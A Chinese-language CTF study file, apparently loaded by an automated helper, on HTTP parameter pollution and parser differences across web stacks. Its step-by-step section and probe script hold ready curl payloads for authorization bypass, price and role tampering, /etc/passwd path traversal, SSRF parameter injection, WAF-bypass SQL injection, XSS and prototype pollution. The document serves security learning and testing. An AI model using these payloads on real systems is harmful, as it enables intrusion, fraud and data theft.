---
title: CTF Web - HTTP 参数污染与解析歧义（HPP）
categories: ["web"]
topics:
  - 重复参数与首个/末个取值差异
  - 数组与嵌套参数注入
  - query/body 混合与 Content-Type 差异
  - JSON 重复键与路径参数
  - 二次解析差与 SSRF
  - WAF 与业务逻辑绕过
signals:
  - hpp
  - "a=1&a=2"
  - "a[]="
  - duplicates
  - parse_str
  - "content-type: multipart/form-data"
  - "matrix variable"
  - "__proto__"
load_when: 目标接口对同名参数、数组语法、query/body 重复、重复 JSON 键或路径分隔符处理不一致，需要绕过校验或篡改业务字段时加载。
---
# HTTP 参数污染与解析歧义（HPP）

> **适用版本**: PHP 8.x（`parse_str` / `$_REQUEST`）、Java Servlet 6 / Spring 6、ASP.NET Core 8（`StringValues`）、Node Express 4（qs）/ Express 5（`simple`）、Rails 7、Go 1.22 `net/http`
> **最后更新**: 2026-12-04
> **覆盖**: 各栈重复参数默认行为、`[]` 与嵌套语法、query 与 body 混用、Content-Type 解析差异、JSON 重复键、路径参数、二次解析差利用链
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 同一个 URL 里能塞 `?a=1&a=2` 而响应不像报错——服务端"选了一个"，不是拒绝。
- 前端有 `URLSearchParams`、`qs.stringify`，或登录/下单请求把参数同时放 query 与 body。
- 出现 `role=`、`price=`、`qty=`、`redirect_uri=`、`next=`、`file=`、`url=` 这类既鉴权又取值的参数名。
- WAF 返回 403 而参数单独出现时放行——典型的"过滤看一个、业务用另一个"。
- 参数带下标：`a[]=1`、`a[0]=1`、`items[0][price]=1`（Spring 矩阵变量 / Rails nested params）。
- 响应里出现 `Array`、`[object Object]`、逗号拼接值，或"参数类型错误"的 500。

### 5 分钟检查清单

```bash
# 1) 三请求基线：单值 / 篡改单值 / 双值（OWASP WSTG 的标准判定法）
for u in 'role=user' 'role=HPP_TEST' 'role=user&role=HPP_TEST'; do
  curl -s -o /dev/null -w "$u -> %{http_code} %{size_download}\n" "http://t/?$u"; done
# 2) 取首个还是末个
curl -s 'http://t/?a=1&a=2' | grep -o 'a=[^&"<]*'
# 3) query 与 body 混用
curl -s -X POST 'http://t/login?role=user' -d 'role=admin'
# 4) 数组语法与嵌套
curl -s 'http://t/?a[]=1&a[]=2'; curl -s 'http://t/?a[0].b=1'
# 5) JSON 重复键（多数解析器保留最后一个）
curl -s -X POST http://t/api -H 'Content-Type: application/json' -d '{"role":"user","role":"admin"}'
# 6) 路径参数分隔符
for s in ';' ',' '.' '%2e' '%3b'; do curl -s -o /dev/null -w "$s -> %{http_code}\n" "http://t/api/1${s}2"; done
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 双值响应的 body 与两次单值都不同 | 阻抗失配（拼接/取集合），最可能可绕 |
| 双值响应等于"第二个值"的单值响应 | 末值生效：PHP / Django / ASP.NET Core |
| 双值响应等于"第一个值"的单值响应 | 首值生效：Java Servlet / Flask / Go |
| 响应报"不能把数组转成字符串" | 解析器出了数组（Express qs / PHP `a[]`），可做类型混淆 |
| 单个值 403、双值 200 | WAF 只查了一个出现处 |
| 路径 `;` 后的段被忽略 | Java 矩阵变量（Tomcat 默认剥 `;`） |

## 核心知识点

### 1. 各栈重复参数的默认行为

同一串 `?color=red&color=blue`，不同栈结果完全不同，这是 HPP 的全部根基。

| 栈 | 默认行为 | 结果 |
| --- | --- | --- |
| ASP.NET / IIS | 全部拼接，逗号分隔 | `red,blue` |
| ASP.NET Core / Kestrel | `StringValues` 全保留，转字符串时逗号连接 | `red,blue` |
| PHP（Apache / php-fpm / Nginx） | 只保留最后一个 | `blue` |
| Java Servlet（Tomcat / Jetty） | `getParameter` 取第一个，`getParameterValues` 全取 | `red` |
| Node Express 4（`qs`）/ Express 5（`simple`） | 重复键全变数组 | `['red','blue']` |
| Node `URLSearchParams.get()` | 取第一个，`getAll()` 全取 | `red` |
| Python Django | `request.GET['k']` 取最后一个，`getlist()` 全取 | `blue` |
| Python Flask | `request.args['k']` 取第一个，`getlist()` 全取 | `red` |
| Go `net/http` | `FormValue()` / `Query().Get()` 取第一个 | `red` |

本机实测佐证（PHP 8.4 / Python 3 / Node 26）：

```
parse_str('a=1&a=2')          -> ["a" => "2"]        # PHP，末值
parse_qs('a=1&a=2')           -> {'a': ['1','2']}    # Python，全保留
querystring.parse('a=1&a=2')  -> { a: ['1','2'] }    # Node，全保留
json.loads('{"a":1,"a":2}')   -> {'a': 2}            # 末键优先
json.loads(..., object_pairs_hook=list) -> [('a',1),('a',2)]   # 全保留
```

### 2. 数组与嵌套参数注入

- PHP：`a[]=1&a[]=2` 得数组（实测 `["1","2"]`）；`a[0].b=1` 的点号转下划线得 `a => [0 => ['b'=>1]]`，`a.b=1` 变键 `a_b`。故 `name=x` 与 `name[y]=x` 是**两个不同的键**：白名单只校验 `name` 时 `name[...]` 就绕过去了。
- Express + `qs`：`a[0].b=1`、`a[$ne]=1` 都会构造对象/数组；`__proto__[x]=1` 在未做原型保护的版本里可触发原型污染（qs 已默认忽略 `__proto__`，**需实测目标版本**）。
- Rails：`user[name]=x` 是 nested params，`user` 变 Hash，`permit` 白名单缺失即批量赋值。Spring：`a[0].b=1` 走 WebDataBinder 嵌套绑定，`/api/users/1;role=admin` 是矩阵变量。

### 3. query 与 body 混合、Content-Type 差异

同一参数出现在两个位置时，框架的"合并视图"决定谁赢：

- PHP `$_REQUEST` 依 `request_order`（发行版 php.ini 常为 `GP`）→ **POST 覆盖 GET**：`POST /?role=user` + body `role=admin` 时 `$_REQUEST['role'] === 'admin'`。
- Flask `request.values` 中 **GET 优先**（同例返回 `user`）。Java Servlet 同名时容器实现不一（Tomcat 取 query 在前），**需实测**。

`Content-Type` 也是歧义源：只有 `application/x-www-form-urlencoded` 的 body 进 `$_POST` / `request.form`，`multipart/form-data` 走另一套解析器（RFC 7578）；若 `multipart` 缺 `boundary`，部分框架回退到 urlencoded 解析，于是可提交"看起来是 multipart、实际被当 urlencoded"的 body 让两侧解析出不同字段。某些代理只认声明的那一种、框架却会尝试多种，就形成解析器差分（与请求走私同源，见 knowledge/web-http2-desync.md）。

### 4. JSON 重复键与路径参数

JSON 规范未定义重复键：Python `json` 取最后一个（实测 `{"a":1,"a":2}` → `2`），多数 JS/PHP 实现同样；但 Java 的某些流式解析器（部分 Jackson 配置、`JsonParser`）会**依次返回两个字段**，于是"第一次读到 user、第二次读到 admin"，两个组件解析同一份 JSON 即可利用。

路径参数：Java Servlet 规范把 `;` 视为路径参数分隔符，`/api/users/1;role=admin` 中 `role=admin` 是矩阵变量，而 `getPathInfo()` 往往只返回 `/api/users/1`，故"鉴权用 pathInfo、业务用矩阵变量"或反之都能绕。`,` 与 `.` 在部分路由里也被当作分隔符（`/api/1,2`、`/api/1.2`）。

### 5. 二次解析差：SSRF、开放重定向、缓存投毒

服务端把用户输入拼进**发往内网的第二条请求**时，编码缺失会让攻击者控制那条请求的结构：

- `%23`（`#`）：`name=peter%23x` 被拼进内网 URL 后，`#` 之后成为 fragment，应用追加的过滤参数整段丢失。
- `%26`（`&`）：`name=peter%26x=1` 新增参数。要覆盖"输入之后才追加"的参数用首值优先的栈（Flask/Go）；要覆盖自身同名参数用末值优先的栈（PHP/Django）。
- `%2f..%2f`：值进入路径时 `peter/../admin` 归一化后直达别的资源。
- JSON 拼接：`{"name":"INPUT","role":"user"}` 注入 `peter","is_admin":true,"x":"y`；末键优先会忽略它，需塞到末尾或利用全遍历解析器。

CDN 缓存与源站以不同规则解析同一请求时，就是 Web Cache Poisoning（见 knowledge/web-cache-deception.md）。

## 攻击链与解题流程

### Step 1：指纹识别栈

```bash
curl -sI http://<TARGET>/ | grep -Ei 'server|x-powered-by|set-cookie'
```

`X-Powered-By: PHP` → 末值；`Set-Cookie: JSESSIONID` → 首值；`connect.sid` → Express 数组；`ARRAffinity` → ASP.NET 逗号拼接。

### Step 2：建立三请求基线，判定阻抗失配

```bash
for u in 'role=user' 'role=HPP_TEST1' 'role=user&role=HPP_TEST1'; do
  curl -s -o /tmp/r -w "$u -> %{http_code} %{size_download}\n" "http://<TARGET>/?$u"
  md5sum /tmp/r; done   # 三次摘要互不相同，说明存在拼接或集合取值
```

失败分支：三次都 403 → 换成鉴权后的接口再测；三次完全一致 → 该参数是首值/末值纯取，转测其他位置（body、header、路径）。

### Step 3：用参数污染绕过鉴权

```bash
# Blogger 式：校验看第一个 blogID，操作看第二个
curl -s -X POST 'http://<TARGET>/add-authors.do' \
  -d 'security_token=<TOKEN>&blogID=attackerblog&blogID=victimblog&authorsList=me@x.com&ok=Invite'
curl -s 'http://<TARGET>/api/profile?user=me&user=admin' -H 'Cookie: SESSION=...'
```

要点：只有"校验处读到 A、执行处读到 B"才是真洞，故两个值必须可区分（`me` / `admin`）。

### Step 4：篡改业务字段（价格 / 数量 / 角色）

```bash
curl -s -X POST 'http://<TARGET>/cart' -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'item=1&qty=1&qty=100000&price=100&price=0.01'
curl -s -X POST 'http://<TARGET>/register' -d 'username=victim&username[role]=admin&username[0]=x'
```

失败分支：被白名单拒 → 试 `role[]=admin`、`role[0]=admin`、`roles[0].name=admin`（不同栈绑定不同）。

### Step 5：query/body 混用与 Content-Type 差分

```bash
curl -s -X POST 'http://<TARGET>/transfer?amount=1&to=me' \
  -H 'Content-Type: application/x-www-form-urlencoded' -d 'amount=9999&to=attacker'
curl -s -X POST 'http://<TARGET>/upload' -H 'Content-Type: multipart/form-data; boundary=X' \
  --data-binary $'--X\r\nContent-Disposition: form-data; name="role"\r\n\r\nadmin\r\n--X--\r\n'
```

### Step 6：JSON 重复键与路径参数

```bash
curl -s -X POST 'http://<TARGET>/api/user' -H 'Content-Type: application/json' \
  -d '{"username":"me","username":"admin","role":"user"}'
curl -s 'http://<TARGET>/api/users/1;role=admin'
curl -s 'http://<TARGET>/api/files/..%2f..%2fetc%2fpasswd'
```

### Step 7：二次解析差打 SSRF / 开放重定向

```bash
curl -s 'http://<TARGET>/search?q=peter%26x=1'         # 内网请求多一个参数
curl -s 'http://<TARGET>/search?q=peter%23x'           # 截断后续参数
curl -s 'http://<TARGET>/proxy?url=http://internal:8080/admin%3fx=1'
```

观察点：返回内容是否变成别的对象、过滤条件是否失效、跳转目标是否变为攻击者域名。

## 常见变体与绕过

- **WAF 拼接绕过**：`page=select 1&page=2,3 from table`——ModSecurity 逐参数放行，ASP.NET 拼接后成为完整注入串（WSTG 记录的经典案例）。
- **CUPS 式 XSS**：`?kerberos=onmouseover=alert(1)&kerberos` 让"只校验第二次出现"的实现漏掉首次出现的危险值。
- **类型混淆**：期望字符串却收到数组，`if (role !== 'admin')` 在数组比较下可能为真，直接跳过检查。
- **原型污染**：`__proto__[isAdmin]=1`、`constructor[prototype][isAdmin]=1`，配合 `qs` 深合并的旧版本。
- **重复 HTTP 头**：`X-Forwarded-For` 双发（`1.1.1.1` 与 `127.0.0.1`），取首/取末不同可绕 IP 白名单或污染审计日志。
- **Cookie 重名与键名变形**：`Cookie: role=user; role=admin`；`Role`、`role `、`role%00`、`%72ole` 让过滤器与实际使用点命中不同键。

## 工具与脚本模板

自动化 HPP 探测（判定首值/末值/拼接）：

```python
import sys, hashlib, requests

BASE, PARAM = sys.argv[1], sys.argv[2]      # http://target/endpoint  role
s = requests.Session()

def probe(pairs):
    r = s.get(BASE, params=pairs, timeout=8)
    return r.status_code, hashlib.md5(r.content).hexdigest()[:8], len(r.content)

a = probe([(PARAM, "AAA")]); b = probe([(PARAM, "BBB")])
c = probe([(PARAM, "AAA"), (PARAM, "BBB")])
print("single=", a, b, "double=", c)
if c[1] == a[1] == b[1]:
    print("[-] 无差异：纯首值/末值取用，或参数未被使用")
elif c[1] == a[1]:
    print("[*] 首值生效（Java/Flask/Go 风格）")
elif c[1] == b[1]:
    print("[*] 末值生效（PHP/Django 风格）")
else:
    print("[+] 阻抗失配：疑似拼接或集合取值，重点跟进")
```

跨位置污染矩阵：把 `params={KEY:"admin"}, data={KEY:"user"}` 与反过来的两发 `requests.post` 各跑一次，谁赢就是谁的合并顺序；JSON 重复键另发 `data='{"role":"user","role":"admin"}'` 加 `Content-Type: application/json` 对照。

路径分隔符批量探测：

```bash
for sep in ';' ',' '.' '%3b' '%2e' '%00' '%2f'; do
  echo -n "$sep -> "; curl -s -o /dev/null -w '%{http_code}\n' "http://target/api/users/1${sep}2"
done
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 看到 `a=1&a=2` 就断定有洞 | 三请求基线：双值响应要与两个单值**都不同**才算失配 |
| 把框架默认当绝对事实 | 版本/中间件/网关会改行为，以目标实测为准 |
| 忽略反向代理 | Nginx/HAProxy 可能重排、去重或解码 query，先对比直连与过代理 |
| 用浏览器地址栏测 HPP | 浏览器与前端路由会改写参数；用 curl/Burp 原始报文 |
| 忘记 URL 编码 | `&`、`#` 必须写成 `%26`、`%23`，否则客户端就截断 |
| 认为 JSON 重复键必然取末个 | Java 流式解析器可能两次都吐出，造成校验读 A、业务读 B |
| 把 `;` 当普通字符 | Tomcat 默认把 `;` 之后当矩阵变量，路由匹配的是 `;` 前 |
| 认为 POST 一定覆盖 GET | 只有 PHP `request_order=GP` 如此；Flask `request.values` 是 GET 优先 |
| 数组注入后没做类型验证 | 观察是否 500（说明真拿到了数组），而不是凭想象继续 |

## 进阶方向

- **解析器差分系统化**：query、body、header、Cookie、JSON、路径六条通道两两组合成"谁先谁后"矩阵，直接对应利用点。
- **与请求走私联动**：前后端对 `Content-Length`/`Transfer-Encoding` 的解析差会把"多出来的参数"送进下一个请求（见 knowledge/web-http2-desync.md）。
- **缓存键与参数污染**：CDN 取缓存键的规则（忽略某些参数、`;` 后不参与）可做 Web Cache Poisoning（见 knowledge/web-cache-deception.md）。
- **原型污染链条**：`qs` 深合并 → `Object.prototype` → 模板引擎 gadget 的 RCE（见 knowledge/web-node-python-rce.md）。
- **二次解析差打 SSRF**：`%26`/`%23` 注入内网请求，是拿云 metadata 的常见跳板（见 knowledge/web-cloud-metadata.md）。

## 参考来源

- [OWASP WSTG: Testing for HTTP Parameter Pollution](https://wstg.owasp.org/latest/11-Injection/03-HTTP_Parameter_Pollution/) — 访问于 2026-12-04
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) — 访问于 2026-12-04
- [PortSwigger: Business logic vulnerabilities](https://portswigger.net/web-security/logic-flaws) — 访问于 2026-12-04
- [PortSwigger: Access control vulnerabilities](https://portswigger.net/web-security/access-control) — 访问于 2026-12-04
- [PHP Manual: parse_str](https://www.php.net/manual/en/function.parse-str.php) — 访问于 2026-12-04
- [ljharb/qs (query string parser)](https://github.com/ljharb/qs) — 访问于 2026-12-04
- [Express API reference (query parser settings)](https://expressjs.com/en/api.html) — 访问于 2026-12-04
- [Spring Framework: Matrix Variables](https://docs.spring.io/spring-framework/reference/web/webmvc/mvc-controller/ann-methods/matrix-variables.html) — 访问于 2026-12-04
- [Rails Guides: Action Controller Overview (nested params)](https://guides.rubyonrails.org/action_controller_overview.html) — 访问于 2026-12-04